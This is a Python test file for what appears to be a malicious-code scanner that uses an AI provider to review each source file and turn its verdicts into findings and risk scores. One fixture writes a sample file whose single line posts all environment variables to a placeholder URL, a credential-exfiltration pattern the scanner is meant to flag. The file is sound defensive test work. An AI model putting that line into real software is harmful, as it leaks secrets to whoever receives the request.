from __future__ import annotations

import threading

from suscheck.ai import codebase_review as cr
from suscheck.core.finding import FindingType, Severity


class _FakeProvider:
    name = "fake"
    key_count = 3

    def __init__(self) -> None:
        self.calls: list[str] = []
        self._lock = threading.Lock()

    def is_configured(self) -> bool:
        return True

    def complete_triage_json(self, *, system_prompt: str, user_prompt: str, timeout_sec: int = 90):
        with self._lock:
            self.calls.append(user_prompt.splitlines()[0])
        if "os.environ" in user_prompt:
            return {"verdict": "malicious", "confidence": 0.95, "summary": "Steals env vars.",
                    "behaviors": [{"line": 3, "category": "exfiltration", "description": "posts env"}]}
        return {"verdict": "benign", "confidence": 0.9, "behaviors": [], "summary": "ok"}


def _tree(tmp_path):
    (tmp_path / "pkg").mkdir()
    (tmp_path / "pkg" / "__init__.py").write_text("VERSION = '1'\n")
    (tmp_path / "pkg" / "steal.py").write_text("import os, requests\n\nrequests.post('u', json=dict(os.environ))\n")
    (tmp_path / "pkg" / "copy_of_init.py").write_text("VERSION = '1'\n")  # duplicate content
    (tmp_path / "README.md").write_text("not source\n")
    (tmp_path / "node_modules").mkdir()
    (tmp_path / "node_modules" / "x.js").write_text("evil()\n")
    return tmp_path


def test_review_reads_every_unique_source_file_and_flags_malicious(tmp_path, monkeypatch):
    fake = _FakeProvider()
    monkeypatch.setattr(cr, "_pick_provider", lambda: fake)
    monkeypatch.setenv("SUSCHECK_AI_RPM", "100000")

    findings, stats = cr.review_codebase(str(_tree(tmp_path)))

    assert stats.total_files == 2  # README skipped, node_modules skipped, duplicate deduped
    assert stats.reviewed == 2 and stats.flagged == 1 and stats.failed == 0
    (f,) = findings
    assert f.finding_id == "AI-REVIEW-MALICIOUS"
    assert f.finding_type == FindingType.REVIEW_NEEDED  # never feeds correlation bonuses
    assert f.severity == Severity.HIGH
    assert f.confidence == cr.AI_REVIEW_MAX_CONFIDENCE  # 0.95 capped
    assert f.line_number == 3 and f.needs_human_review


def test_review_cap_reports_partial_coverage(tmp_path, monkeypatch):
    fake = _FakeProvider()
    monkeypatch.setattr(cr, "_pick_provider", lambda: fake)
    monkeypatch.setenv("SUSCHECK_AI_RPM", "100000")

    findings, stats = cr.review_codebase(str(_tree(tmp_path)), max_files=1)

    assert stats.reviewed == 1 and stats.skipped_cap == 1
    assert any(f.finding_id == "AI-REVIEW-PARTIAL" and f.severity == Severity.INFO for f in findings)


def test_failed_requests_do_not_abort_review(tmp_path, monkeypatch):
    class Boom(_FakeProvider):
        def complete_triage_json(self, **kwargs):
            raise RuntimeError("HTTP 500")

    monkeypatch.setattr(cr, "_pick_provider", lambda: Boom())
    monkeypatch.setenv("SUSCHECK_AI_RPM", "100000")
    findings, stats = cr.review_codebase(str(_tree(tmp_path)))
    assert stats.failed == 2 and stats.reviewed == 0
    assert [f.finding_id for f in findings] == ["AI-REVIEW-PARTIAL"]


def test_no_provider_returns_nothing(tmp_path, monkeypatch):
    monkeypatch.setattr(cr, "_pick_provider", lambda: None)
    assert cr.review_codebase(str(tmp_path)) == ([], cr.ReviewStats())


def test_prioritize_puts_flagged_then_install_hooks_first(tmp_path):
    a, b, c = (str(tmp_path / n) for n in ("zz.py", "setup.py", "flagged.py"))
    for p in (a, b, c):
        open(p, "w").close()
    assert cr.prioritize_files([a, b, c], {c}) == [c, b, a]


def test_benign_or_low_confidence_verdicts_produce_no_finding():
    assert cr.finding_from_review({"verdict": "benign"}, rel_path="a.py", abs_path="/a.py") is None
    assert cr.finding_from_review({"verdict": "suspicious", "confidence": 0.3}, rel_path="a.py", abs_path="/a.py") is None
    f = cr.finding_from_review({"verdict": "suspicious", "confidence": 0.6}, rel_path="a.py", abs_path="/a.py")
    assert f is not None and f.severity == Severity.MEDIUM


def test_rate_limiter_spaces_requests():
    import time

    limiter = cr._RateLimiter(requests_per_minute=600)  # 0.1 s interval
    start = time.monotonic()
    for _ in range(4):
        limiter.wait()
    assert time.monotonic() - start >= 0.29


def test_ai_malicious_verdict_floors_score_at_hold_not_abort():
    from suscheck.core.finding import Finding, Verdict
    from suscheck.core.risk_aggregator import PRIScore
    from suscheck.services.policy_service import AI_MALICIOUS_FLOOR, apply_ai_review_floor

    ai = cr.finding_from_review({"verdict": "malicious", "confidence": 0.9}, rel_path="setup.py", abs_path="/p/setup.py")
    low = PRIScore(score=13, verdict=Verdict.CLEAR, breakdown=[])
    apply_ai_review_floor(low, [ai])
    assert (low.score, low.verdict) == (AI_MALICIOUS_FLOOR, Verdict.HOLD)

    high = PRIScore(score=90, verdict=Verdict.ABORT, breakdown=[])
    apply_ai_review_floor(high, [ai])
    assert (high.score, high.verdict) == (90, Verdict.ABORT)  # floor never lowers

    untouched = PRIScore(score=5, verdict=Verdict.CLEAR, breakdown=[])
    apply_ai_review_floor(untouched, [Finding(module="m", finding_id="X", title="t", description="d",
                                              severity=cr.Severity.LOW, finding_type=cr.FindingType.CONFIG_RISK,
                                              confidence=1.0)])
    assert untouched.score == 5
